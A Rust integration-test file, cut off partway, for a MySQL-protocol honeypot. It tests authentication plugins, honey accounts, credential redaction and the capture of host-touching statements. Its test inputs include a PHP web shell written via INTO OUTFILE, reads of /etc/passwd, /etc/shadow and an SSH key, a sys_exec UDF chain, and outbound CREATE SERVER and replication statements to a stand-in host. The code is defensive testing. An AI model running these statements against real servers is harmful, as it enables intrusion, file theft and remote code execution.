#![cfg(feature = "svc-mysql")]
//! End-to-end tests of the `mysql` service on a farm node: the persona's greeting, TLS,
//! `caching_sha2_password`, `mysql_native_password`, `mysql_clear_password` and
//! `sha256_password` decided by the honey accounts, queries answered from the dialect,
//! statements that would touch the host captured and refused, LOCAL INFILE never requested,
//! descriptor-driven differences on the wire, the statement budget, cancellation, `--check`,
//! account passwords kept out of events and logs, arbitrary bytes, and a MySQL-family CLI.

use crate::common;
use crate::svc_mysql_support;

use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Duration;

use common::*;
use proptest::prelude::*;
use proptest::test_runner::{Config, TestCaseError, TestRunner};
use rsh_base::SystemEnv;
use rsh_farm::NodeConfig;
use rsh_farm::frontend::Endpoint;
use rsh_farm::frontend::channel::ChannelFrontend;
use serde_json::Value;
use svc_mysql_support::*;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

fn dump(v: &[&Value]) -> String {
    v.iter()
        .map(|e| e.to_string())
        .collect::<Vec<_>>()
        .join("\n")
}

fn raw_payloads(farm: &Farm) -> Vec<String> {
    farm.publisher
        .messages()
        .iter()
        .map(|m| String::from_utf8_lossy(&m.payload).into_owned())
        .collect()
}

// ---------------------------------------------------------------------------------------------
// Greeting, TLS, caching_sha2, queries
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn greeting_from_the_persona_then_caching_sha2_over_tls_and_queries() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let mut c = MyConn::connect(addr).await;
    let g = c.greeting.clone();
    assert_eq!(g.protocol, 10);
    assert_eq!(g.version, "7.3.0-illustrative-alpha");
    assert_eq!(g.plugin, "caching_sha2_password");
    assert_eq!(g.charset, 255);
    assert_eq!(g.status, 2);
    assert!((1000..=1999).contains(&g.connection_id), "{g:?}");
    assert_eq!(g.scramble.len(), 20, "{g:?}");
    assert!(g.capabilities & caps::SSL != 0, "{g:?}");
    assert!(g.capabilities & caps::LOCAL_FILES != 0, "{g:?}");
    c.starttls().await;
    let l = c.login(APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");
    assert_eq!(l.fast_auth, Some(3), "{l:?}");

    let r = c.query("SELECT VERSION()").await;
    assert_eq!(r.first(), Some("7.3.0-illustrative-alpha"), "{r:?}");
    let r = c
        .query("select current_user(), database(), connection_id()")
        .await;
    assert_eq!(
        r.rows,
        vec![vec![
            Some("appuser@%".into()),
            Some("app".into()),
            Some(g.connection_id.to_string())
        ]],
        "{r:?}"
    );
    let r = c.query("SHOW DATABASES").await;
    assert_eq!(r.rows.len(), 3, "{r:?}");
    let r = c
        .query("SELECT user, authentication_string FROM mysql.user")
        .await;
    assert_eq!(r.error.as_ref().map(|e| e.code), Some(7143), "{r:?}");
    let r = c.query("frobnicate the widgets").await;
    let e = r.error.clone().unwrap_or_default();
    assert_eq!((e.code, e.state.as_str()), (7007, "42000"), "{r:?}");
    assert!(
        e.message.starts_with("Illustrative syntax complaint near"),
        "{e:?}"
    );
    // COM_PING and COM_INIT_DB.
    c.command(0x0e, &[]).await;
    assert_eq!(c.read_response().await.first_bytes, vec![0x00]);
    c.command(0x02, b"shop").await;
    assert_eq!(c.read_response().await.first_bytes, vec![0x00]);
    c.command(0x02, b"nope").await;
    let r = c.read_response().await;
    assert_eq!(r.error.map(|e| e.code), Some(7002));
    c.quit().await;
    drop(c);

    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let ssl = db_events(&v, "SSLRequest");
    assert_eq!(ssl.len(), 1, "{v:?}");
    assert_eq!(
        ssl[0].pointer("/rshoney/db/accepted"),
        Some(&Value::Bool(true))
    );
    let hello = db_events(&v, "HandshakeResponse");
    assert_eq!(hello.len(), 1, "{v:?}");
    let h = hello[0];
    assert_eq!(str_at(h, "/rshoney/db/system"), "mysql");
    assert_eq!(str_at(h, "/rshoney/db/user"), "appuser", "{h}");
    assert_eq!(str_at(h, "/rshoney/db/database"), "app", "{h}");
    assert_eq!(
        str_at(h, "/rshoney/db/application_name"),
        "rsh-farm-it",
        "{h}"
    );
    assert_eq!(
        str_at(h, "/rshoney/db/plugin"),
        "caching_sha2_password",
        "{h}"
    );
    let sha = str_at(h, "/rshoney/db/handshake_packet/sha256");
    let packet = farm
        .object(sha)
        .unwrap_or_else(|| panic!("handshake response not stored: {h}"));
    assert!(packet.windows(7).any(|w| w == b"appuser"), "{packet:?}");
    // It holds the client's answer to the challenge, and the manifest says so too.
    assert_eq!(
        str_at(h, "/rshoney/db/handshake_packet/access"),
        "credential"
    );
    let labels = artifact_labels(&farm, &v);
    assert!(
        labels
            .iter()
            .any(|(d, l)| d == sha && l.ends_with(CREDENTIAL_MARK)),
        "{labels:?}"
    );
    assert_eq!(of_dataset(&v, "rshoney.tls").len(), 1, "{v:?}");
    assert_eq!(db_events(&v, "COM_PING").len(), 1, "{v:?}");
    assert_eq!(db_events(&v, "COM_INIT_DB").len(), 2, "{v:?}");

    let ok = my_credentials(&v, "accepted");
    assert_eq!(ok.len(), 1, "{}", dump(&ok));
    assert_eq!(
        str_at(ok[0], "/rshoney/credential/mechanism"),
        "caching_sha2_password"
    );
    assert_eq!(
        ok[0].pointer("/rshoney/credential/honey_account"),
        Some(&Value::Bool(true))
    );
    assert_eq!(
        ok[0].pointer("/rshoney/credential/verified"),
        Some(&Value::Bool(true))
    );
    let version = commands(&v, "SELECT VERSION()");
    assert_eq!(str_at(version[0], "/rshoney/response/basis"), "exact");
    let miss = commands(&v, "frobnicate");
    assert_eq!(str_at(miss[0], "/rshoney/response/basis"), "degraded");
    assert_eq!(of_dataset(&v, "rshoney.command").len(), 5, "{v:?}");
    assert_eq!(
        summaries(&v)[0].pointer("/rshoney/connection/tls_upgraded"),
        Some(&Value::Bool(true))
    );
    assert_eq!(
        str_at(summaries(&v)[0], "/rshoney/connection/engine"),
        "mysql"
    );
    farm.stop().await;
}

/// `caching_sha2_password` full authentication on a plain connection: fast authentication
/// fails (the scramble was made with another password), the client fetches the persona's
/// public key and sends the password RSA-encrypted. Only HoneyAuth decides: the honey
/// password is accepted (its secret redacted), a guess is refused (kept in clear); both carry
/// the RSA path and the key request.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn caching_sha2_full_authentication_over_rsa_on_a_plain_connection() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let persona = std::fs::read_to_string(fixtures().join("illustrative-my-decoy-a.yaml"))
        .unwrap_or_else(|e| panic!("{e}"));

    let mut c = MyConn::connect(addr).await;
    let (l, pem) = c.login_rsa(APPUSER.0, "not-the-password", APPUSER.1).await;
    assert!(l.ok, "{l:?}");
    assert_eq!(l.fast_auth, Some(4));
    assert!(pem.starts_with("-----BEGIN PUBLIC KEY-----"), "{pem}");
    // The decoy's own key: the one in the persona is a checked-in lab key, never served.
    let body: String = pem.lines().filter(|l| !l.starts_with("-----")).collect();
    let persona_text: String = persona.split_whitespace().collect();
    assert!(persona.contains("BEGIN PUBLIC KEY"), "fixture has a key");
    assert!(
        !persona_text.contains(&body),
        "the persona's lab key was served"
    );
    let r = c.query("SELECT VERSION()").await;
    assert_eq!(r.first(), Some("7.3.0-illustrative-alpha"), "{r:?}");
    c.quit().await;
    drop(c);

    let mut c = MyConn::connect(addr).await;
    let (l, again) = c
        .login_rsa(APPUSER.0, "not-the-password", "guess-over-rsa")
        .await;
    assert!(!l.ok, "{l:?}");
    assert_eq!(again, pem, "one key per decoy, not per connection");
    drop(c);

    let v = farm.wait_summaries(2).await;
    assert_events_valid(&v);
    let creds = of_dataset(&v, "rshoney.credential");
    let path_of = |e: &Value| e.pointer("/rshoney/credential/password_path").cloned();
    let ok = my_credentials(&v, "accepted");
    assert_eq!(ok.len(), 1, "{}", dump(&creds));
    assert!(
        path_of(ok[0]).is_some_and(|p| p.to_string().contains("rsa")),
        "{}",
        ok[0]
    );
    assert_eq!(
        ok[0].pointer("/rshoney/credential/public_key_requested"),
        Some(&Value::Bool(true)),
        "{}",
        ok[0]
    );
    assert_eq!(
        str_at(ok[0], "/rshoney/credential/secret/state"),
        "redacted"
    );
    let refused = my_credentials(&v, "rejected");
    assert!(
        refused
            .iter()
            .any(|e| str_at(e, "/rshoney/credential/secret/state") == "clear"
                && path_of(e).is_some_and(|p| p.to_string().contains("rsa"))),
        "{}",
        dump(&refused)
    );
    for p in raw_payloads(&farm) {
        assert!(!p.contains(APPUSER.1), "{p}");
    }
    farm.stop().await;
}

/// Prepared statements: `COM_STMT_PREPARE` and `COM_STMT_EXECUTE` are answered from the
/// dialect like `COM_QUERY` (binary rows), each is a statement event with its path, and an
/// execution parameter that carries a honey password is redacted.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn prepared_statements_are_answered_and_reported_with_redacted_parameters() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let (mut c, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");

    let (id, params, columns) = c
        .prepare("SELECT VERSION()")
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!((params, columns), (0, 1));
    let rows = c.execute(id, &[]).await.unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(rows.len(), 1, "{rows:?}");
    let row = &rows[0];
    assert_eq!(row.first(), Some(&0x00), "binary row header: {row:?}");
    assert!(
        row.windows(24).any(|w| w == b"7.3.0-illustrative-alpha"),
        "{row:?}"
    );

    // A parameterised statement of the dialect: id 2 (LONGLONG) has its own answer.
    let (id2, params, columns) = c
        .prepare("SELECT name, balance, created FROM app.users WHERE id = ?")
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!((params, columns), (1, 3));
    let rows = c
        .execute(id2, &[(0x08, Some(2i64.to_le_bytes().to_vec()))])
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(rows.len(), 1, "{rows:?}");
    assert!(rows[0].windows(3).any(|w| w == b"bob"), "{rows:?}");
    // A parameter that carries the account's password (VAR_STRING, length-prefixed): the
    // general answer, and the value redacted in the event.
    let mut value = vec![u8::try_from(APPUSER.1.len()).unwrap_or(0)];
    value.extend_from_slice(APPUSER.1.as_bytes());
    let rows = c
        .execute(id2, &[(0xfd, Some(value))])
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(rows.len(), 2, "{rows:?}");
    // An unknown statement id: the persona's error, the session goes on.
    let e = c.execute(id2 + 100, &[]).await.err();
    assert!(e.is_some(), "unknown statement id answered");
    let r = c.query("SELECT VERSION()").await;
    assert_eq!(r.first(), Some("7.3.0-illustrative-alpha"), "{r:?}");
    c.quit().await;
    drop(c);

    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let statements = of_dataset(&v, "rshoney.command");
    let path = |e: &Value| str_at(e, "/rshoney/command/path").to_owned();
    for p in ["prepare", "execute"] {
        assert!(
            statements.iter().any(|e| path(e) == p),
            "no {p} statement: {}",
            dump(&statements)
        );
    }
    let executed: Vec<&&Value> = statements
        .iter()
        .filter(|e| path(e) == "execute" && e.to_string().contains("app.users"))
        .collect();
    assert_eq!(executed.len(), 2, "{}", dump(&statements));
    assert!(
        executed
            .iter()
            .any(|e| e.to_string().contains("[redacted]")),
        "{executed:?}"
    );
    for p in raw_payloads(&farm) {
        assert!(!p.contains(APPUSER.1), "{p}");
    }
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Every plugin, every attempt
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_plugin_attempt_is_a_credential_and_only_honey_auth_decides() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);

    // Native, switched from the greeting's caching_sha2.
    let (mut c, l) = MyConn::open(addr, false, LEGACY.0, LEGACY.1, None).await;
    assert!(l.ok, "{l:?}");
    assert_eq!(
        l.plugins,
        vec!["caching_sha2_password", "mysql_native_password"]
    );
    c.quit().await;
    let (_c, l) = MyConn::open(addr, false, LEGACY.0, "Legacy-md5-pass", None).await;
    let e = l.error.clone().unwrap_or_default();
    assert_eq!(e.code, 7001, "{l:?}");
    assert!(
        e.message.starts_with("Illustrative refusal for 'legacy'@"),
        "{e:?}"
    );
    // Clear text plugin.
    let (mut c, l) = MyConn::open(addr, false, CLEARUSER.0, CLEARUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");
    assert_eq!(
        l.plugins.last().map(String::as_str),
        Some("mysql_clear_password")
    );
    c.quit().await;
    // sha256 over TLS.
    let (mut c, l) = MyConn::open(addr, true, SHAUSER.0, SHAUSER.1, None).await;
    assert!(l.ok, "{l:?}");
    assert_eq!(
        l.plugins.last().map(String::as_str),
        Some("sha256_password")
    );
    c.quit().await;
    // caching_sha2 with a wrong password: full authentication over TLS, refused.
    let (_c, l) = MyConn::open(addr, true, APPUSER.0, "wrong-guess", None).await;
    assert_eq!(l.fast_auth, Some(4), "{l:?}");
    assert!(!l.ok, "{l:?}");
    // An unknown account goes through the same exchange and fails the same way.
    let (_c, l) = MyConn::open(addr, true, "ghost", "whatever", None).await;
    assert_eq!(l.error.map(|e| e.code), Some(7001));

    let v = farm.wait_summaries(6).await;
    assert_events_valid(&v);
    let ok = my_credentials(&v, "accepted");
    let bad = my_credentials(&v, "rejected");
    let summary = |e: &&Value| {
        (
            str_at(e, "/user/name").to_owned(),
            str_at(e, "/rshoney/credential/mechanism").to_owned(),
        )
    };
    let ok_users: Vec<_> = ok.iter().map(summary).collect();
    assert!(
        ok_users.contains(&("legacy".into(), "mysql_native_password".into())),
        "{ok_users:?}"
    );
    assert!(
        ok_users.contains(&("clearuser".into(), "mysql_clear_password".into())),
        "{ok_users:?}"
    );
    assert!(
        ok_users.contains(&("shauser".into(), "sha256_password".into())),
        "{ok_users:?}"
    );
    assert_eq!(ok.len(), 3, "{}", dump(&ok));
    // Wrong legacy, wrong appuser, ghost, plus the initial responses captured before each
    // plugin switch (decision reject).
    assert!(bad.len() >= 3, "{}", dump(&bad));
    // An account's clear password is redacted; the wrong guess stays clear.
    for e in &ok {
        if str_at(e, "/rshoney/credential/secret_kind") == "plaintext" {
            assert_eq!(
                str_at(e, "/rshoney/credential/secret/state"),
                "redacted",
                "{e}"
            );
        }
    }
    assert!(
        bad.iter().any(|e| str_at(e, "/user/name") == "appuser"
            && str_at(e, "/rshoney/credential/secret/state") == "clear"),
        "{}",
        dump(&bad)
    );
    for p in raw_payloads(&farm) {
        for pass in [APPUSER.1, LEGACY.1, CLEARUSER.1, SHAUSER.1] {
            assert!(!p.contains(pass), "{pass} published: {p}");
        }
    }
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Host-touching statements, LOCAL INFILE
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn host_statements_are_captured_stored_and_answered_never_run() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let (mut c, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");

    let outfile = "SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/rshx.php'";
    let r = c.query(outfile).await;
    let e = r.error.clone().unwrap_or_default();
    assert_eq!(
        (e.code, e.message.as_str()),
        (
            7101,
            "Illustrative: the file privilege is restricted on this server"
        ),
        "{r:?}"
    );
    let r = c
        .query("SELECT 0x7f454c46 INTO DUMPFILE '/usr/lib/mysql/plugin/lib_rsh.so'")
        .await;
    assert_eq!(r.error.map(|e| e.code), Some(7101));
    let r = c.query("SELECT LOAD_FILE('/etc/passwd')").await;
    assert_eq!(r.error.map(|e| e.code), Some(7101));
    let r = c.query("LOAD DATA INFILE '/etc/shadow' INTO TABLE t").await;
    assert_eq!(r.error.map(|e| e.code), Some(7101));
    let r = c
        .query("CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys.so'")
        .await;
    assert_eq!(r.error.map(|e| e.code), Some(7102));
    let r = c.query("SELECT sys_exec('id > /tmp/rsh_owned')").await;
    assert_eq!(r.error.map(|e| e.code), Some(7102));
    let r = c.query("INSTALL PLUGIN rsh SONAME 'rsh.so'").await;
    assert_eq!(r.error.map(|e| e.code), Some(7102));
    // Outbound: answered from the dialect's recording.
    let r = c
        .query(
            "CREATE SERVER loot FOREIGN DATA WRAPPER mysql OPTIONS (HOST '203.0.113.5', \
             USER 'x', PASSWORD 'y')",
        )
        .await;
    assert_eq!(r.error.map(|e| e.code), Some(7144));
    // LOCAL INFILE: refused by the persona, never requested from the client.
    let r = c
        .query("LOAD DATA LOCAL INFILE '/home/victim/.ssh/id_rsa' INTO TABLE t")
        .await;
    assert_eq!(r.first_bytes, vec![0xff], "{r:?}");
    assert_eq!(r.error.map(|e| e.code), Some(7009));
    c.quit().await;
    drop(c);

    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    for p in ["/var/www/html/rshx.php", "/tmp/rsh_owned"] {
        assert!(!std::path::Path::new(p).exists(), "{p} was created");
    }
    let files: Vec<&Value> = of_dataset(&v, "rshoney.file")
        .into_iter()
        .filter(|e| str_at(e, "/rshoney/artifact/via") == "mysql")
        .collect();
    assert_eq!(files.len(), 8, "{}", dump(&files));
    let mut texts = Vec::new();
    for f in &files {
        let sha = str_at(f, "/rshoney/artifact/object/sha256");
        let body = farm
            .object(sha)
            .unwrap_or_else(|| panic!("captured statement not stored: {f}"));
        texts.push(String::from_utf8_lossy(&body).into_owned());
    }
    assert!(texts.iter().any(|t| t == outfile), "{texts:?}");
    assert!(
        texts.iter().any(|t| t.contains("lib_mysqludf_sys.so")),
        "{texts:?}"
    );
    let refused = db_events(&v, "LocalInfileRequest");
    assert_eq!(refused.len(), 1, "{v:?}");
    assert_eq!(
        str_at(refused[0], "/rshoney/db/path"),
        "/home/victim/.ssh/id_rsa"
    );
    let local = commands(&v, "LOCAL INFILE");
    assert_eq!(str_at(local[0], "/rshoney/command/outcome"), "refused");
    assert_eq!(str_at(local[0], "/rshoney/response/basis"), "class");
    for e in commands(&v, "INTO OUTFILE") {
        assert_eq!(str_at(e, "/rshoney/response/basis"), "class", "{e}");
        assert!(
            e.pointer("/rshoney/command/targets")
                .and_then(Value::as_array)
                .is_some_and(|t| t.iter().any(|x| x == "/var/www/html/rshx.php")),
            "{e}"
        );
    }
    farm.stop().await;
}

/// A password the attacker writes in a statement is in its credential event only: not in the
/// file event of the captured statement, whose name and targets may be connection strings.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_attackers_password_is_in_its_credential_event_only() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let (mut c, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");
    for sql in [
        "CHANGE MASTER TO MASTER_HOST='203.0.113.5', MASTER_PASSWORD='Attacker-pw-81'",
        "CHANGE REPLICATION SOURCE TO SOURCE_HOST='203.0.113.5', SOURCE_PASSWORD='Attacker-pw-82'",
        "CREATE SERVER s FOREIGN DATA WRAPPER mysql OPTIONS (HOST '203.0.113.5', \
         PASSWORD 'Attacker-pw-83')",
        "CREATE TABLE t (id int) ENGINE=FEDERATED \
         CONNECTION='mysql://fed:Attacker-pw-84@203.0.113.5:3306/d/t'",
    ] {
        let _ = c.query(sql).await;
    }
    c.quit().await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let files = of_dataset(&v, "rshoney.file");
    assert!(
        files.iter().any(|f| f.to_string().contains("<redacted>")),
        "no captured target was cut: {}",
        dump(&files)
    );
    for p in raw_payloads(&farm) {
        assert!(
            p.contains("\"rshoney.credential\"") || !p.contains("Attacker-pw-8"),
            "{p}"
        );
    }
    // The stored statements still hold the passwords: marked, here and in the manifest.
    let labels = artifact_labels(&farm, &v);
    for f in &files {
        assert_eq!(str_at(f, "/rshoney/artifact/access"), "credential", "{f}");
        let sha = str_at(f, "/rshoney/artifact/object/sha256");
        assert!(
            labels
                .iter()
                .any(|(d, l)| d == sha && l.ends_with(CREDENTIAL_MARK)),
            "{labels:?}"
        );
    }
    let credentials = of_dataset(&v, "rshoney.credential");
    for password in ["81", "82", "83", "84"].map(|n| format!("Attacker-pw-{n}")) {
        assert!(
            credentials
                .iter()
                .any(|e| e.to_string().contains(&password)),
            "{password}: {}",
            dump(&credentials)
        );
    }
    farm.stop().await;
}

/// One statement can write more passwords than a request reports: the events that keep the
/// others say how many, and that reading them takes the right to read credentials.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn passwords_past_what_a_statement_reports_are_counted_and_marked() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let (mut c, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");
    let users: Vec<String> = (0..258)
        .map(|i| format!("u{i} IDENTIFIED BY 'Many-pw-{i:03}'"))
        .collect();
    let _ = c.query(&format!("CREATE USER {}", users.join(", "))).await;
    c.quit().await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    let reported = of_dataset(&v, "rshoney.credential")
        .iter()
        .filter(|e| str_at(e, "/rshoney/credential/mechanism") == "mysql_statement")
        .count();
    assert_eq!(reported, 256);
    // The statement's event is cut long before the last passwords: the two that have no
    // credential event are counted in one of their own.
    let counted: Vec<&Value> = of_dataset(&v, "rshoney.anomaly")
        .into_iter()
        .filter(|e| e.to_string().contains("passwords_not_reported"))
        .collect();
    assert_eq!(counted.len(), 1, "{v:?}");
    assert!(
        counted[0].to_string().contains("\\\"count\\\":2"),
        "{}",
        counted[0]
    );
    farm.stop().await;
}

/// A length limit keeps no start of a honey password: neither the engine's (1024 bytes in this
/// persona) nor the farm's (1024 characters).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cut_statement_keeps_no_start_of_a_honey_password() {
    for variant in [Variant::B, Variant::A] {
        let mut farm = my_farm(variant).await;
        let addr = farm.addr(DECOY_IP, MY);
        let (mut c, l) = MyConn::open(addr, false, LEGACY.0, LEGACY.1, None).await;
        assert!(l.ok, "{l:?}");
        // Eight bytes of the password are within the limit.
        let filler = "x".repeat(1024 - "SELECT '".len() - 8);
        let _ = c.query(&format!("SELECT '{filler}{}'", APPUSER.1)).await;
        c.quit().await;
        drop(c);
        let v = farm.wait_summaries(1).await;
        assert!(!commands(&v, "SELECT '").is_empty(), "{v:?}");
        for p in raw_payloads(&farm) {
            assert!(!p.contains(&APPUSER.1[..6]), "{p}");
        }
        farm.stop().await;
    }
}

fn infile_statement() -> impl Strategy<Value = String> {
    let path = "[ -~]{0,40}";
    prop_oneof![
        (path, any::<bool>()).prop_map(|(p, low)| format!(
            "LOAD DATA {}LOCAL INFILE '{}' INTO TABLE t",
            if low { "LOW_PRIORITY " } else { "" },
            p.replace('\'', "")
        )),
        path.prop_map(|p| format!(
            "load xml local infile \"{}\" into table t",
            p.replace('"', "")
        )),
        path.prop_map(|p| format!(
            "/*x*/ LoAd DaTa LoCaL InFiLe '{}' REPLACE INTO TABLE t",
            p.replace('\'', "")
        )),
        "[ -~]{0,120}",
        prop::collection::vec(any::<u8>(), 0..200)
            .prop_map(|b| String::from_utf8_lossy(&b).into_owned()),
        "(LOAD|load|SELECT|INSERT|LOCAL|INFILE|DATA|XML|'x'|INTO|TABLE|OUTFILE| |;|\\(|\\))*",
    ]
}

/// For any statement, the first packet of every response is an OK, an ERR or a result set:
/// never a LOCAL INFILE request (0xFB), even to a client that announces `LOCAL_FILES`.
#[test]
fn the_service_never_asks_the_client_for_a_local_file() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    let farm = rt.block_on(my_farm_with(Variant::A, |_| {}));
    let addr = farm.addr(DECOY_IP, MY);
    let open = |caps_extra: u32| {
        rt.block_on(async {
            let mut c = MyConn::connect(addr).await;
            c.caps |= caps_extra;
            let l = c.login(LEGACY.0, LEGACY.1, Some("app")).await;
            assert!(l.ok, "{l:?}");
            c
        })
    };
    let conn = std::cell::RefCell::new(Some(open(caps::LOCAL_FILES)));
    let mut runner = TestRunner::new(Config {
        cases: 150,
        failure_persistence: None,
        ..Config::default()
    });
    let count = std::cell::Cell::new(0u32);
    let result = runner.run(&infile_statement(), |sql| {
        count.set(count.get() + 1);
        // The descriptor allows 200 statements per session: a fresh session every 100.
        if count.get().is_multiple_of(100) {
            conn.borrow_mut().take();
        }
        let taken = conn.borrow_mut().take();
        let mut c = match taken {
            Some(c) => c,
            None => open(caps::LOCAL_FILES),
        };
        let r = rt.block_on(c.query(&sql));
        prop_assert!(
            !r.first_bytes.contains(&0xfb),
            "LOCAL INFILE request for {sql:?}: {r:?}"
        );
        let lower = sql.to_ascii_lowercase();
        if lower.trim_start().starts_with("load") && lower.contains("local infile") {
            prop_assert!(r.error.is_some(), "{sql:?}: {r:?}");
        }
        if !r.closed {
            *conn.borrow_mut() = Some(c);
        }
        Ok(())
    });
    if let Err(e) = result {
        panic!("{e}");
    }
    drop(conn.take());
    let mut farm = farm;
    let v = farm.event_values();
    assert!(!db_events(&v, "LocalInfileRequest").is_empty());
    rt.block_on(farm.stop());
}

// ---------------------------------------------------------------------------------------------
// Descriptors drive the wire
// ---------------------------------------------------------------------------------------------

/// What one descriptor shows a client.
#[derive(Debug)]
struct Face {
    greeting: Greeting,
    miss: Err,
    outfile: QueryOut,
}

async fn face(addr: SocketAddr) -> Face {
    let (mut c, l) = MyConn::open(addr, false, LEGACY.0, LEGACY.1, None).await;
    assert!(l.ok, "{l:?}");
    let miss = c.query("frobnicate").await.error.unwrap_or_default();
    let outfile = c.query("SELECT 1 INTO OUTFILE '/tmp/x'").await;
    c.quit().await;
    Face {
        greeting: c.greeting.clone(),
        miss,
        outfile,
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_descriptors_answer_differently_on_the_wire() {
    let mut farm = my_farm(Variant::A).await;
    let a = face(farm.addr(DECOY_IP, MY)).await;
    farm.wait_summaries(1).await;
    farm.stop().await;
    let mut farm = my_farm(Variant::B).await;
    let b = face(farm.addr(DECOY_IP, MY)).await;
    farm.wait_summaries(1).await;

    assert_eq!(b.greeting.version, "5.9.77-fictional-beta");
    assert_ne!(a.greeting.version, b.greeting.version);
    assert_eq!(b.greeting.plugin, "mysql_native_password");
    assert_ne!(a.greeting.plugin, b.greeting.plugin);
    assert_eq!(b.greeting.charset, 8);
    assert_ne!(a.greeting.charset, b.greeting.charset);
    assert!((50..=60).contains(&b.greeting.connection_id), "{b:?}");
    // B offers no TLS; A does.
    assert_eq!(b.greeting.capabilities & caps::SSL, 0, "{b:?}");
    assert_ne!(a.greeting.capabilities, b.greeting.capabilities);
    assert_ne!(a.miss, b.miss, "{a:?} {b:?}");
    assert_eq!(b.miss.code, 9064);
    // A refuses the OUTFILE statement, B pretends it worked.
    assert_eq!(
        a.outfile.error.as_ref().map(|e| e.code),
        Some(7101),
        "{a:?}"
    );
    assert!(b.outfile.error.is_none(), "{b:?}");
    assert_eq!(b.outfile.affected_rows, Some(1), "{b:?}");
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// Limits and cancellation
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_statement_budget_ends_the_session() {
    let mut farm = my_farm(Variant::B).await;
    let (mut c, l) = MyConn::open(farm.addr(DECOY_IP, MY), false, LEGACY.0, LEGACY.1, None).await;
    assert!(l.ok, "{l:?}");
    for _ in 0..3 {
        let r = c.query("SELECT 1").await;
        assert_eq!(r.first(), Some("1"), "{r:?}");
    }
    let r = c.query("SELECT 1").await;
    assert_eq!(r.error.as_ref().map(|e| e.code), Some(9302), "{r:?}");
    assert!(c.closed_within(Duration::from_secs(10)).await);
    let v = farm.wait_summaries(1).await;
    assert_eq!(
        str_at(summaries(&v)[0], "/rshoney/connection/close_reason"),
        "statement_limit"
    );
    assert_eq!(of_dataset(&v, "rshoney.command").len(), 4, "{v:?}");
    assert_events_valid(&v);
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn cancelling_the_decoy_ends_the_session_promptly() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let (mut idle, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, None).await;
    assert!(l.ok, "{l:?}");
    // One session idle after login, one waiting after the greeting.
    let mut waiting = MyConn::connect(addr).await;
    tokio::time::sleep(Duration::from_millis(200)).await;
    let decoy = farm.fleet.decoy.to_string();
    let started = std::time::Instant::now();
    farm.node().safety().kill_decoy(&decoy, "test");
    farm.node().sync_safety();
    assert!(idle.closed_within(Duration::from_secs(10)).await);
    assert!(waiting.closed_within(Duration::from_secs(10)).await);
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "{:?}",
        started.elapsed()
    );
    let v = farm.wait_summaries(2).await;
    for s in summaries(&v) {
        assert_eq!(
            str_at(s, "/rshoney/connection/close_reason"),
            "cancelled",
            "{s}"
        );
    }
    assert_events_valid(&v);
    farm.stop().await;
}

// ---------------------------------------------------------------------------------------------
// --check and build errors
// ---------------------------------------------------------------------------------------------

async fn check_with(
    variant: Variant,
    edit: impl FnOnce(&mut NodeConfig),
) -> rsh_farm::check::CheckReport {
    let dir = tempfile::tempdir().unwrap_or_else(|e| panic!("{e}"));
    let fleet = Fleet::new();
    let mut config = base_config(dir.path(), &fleet);
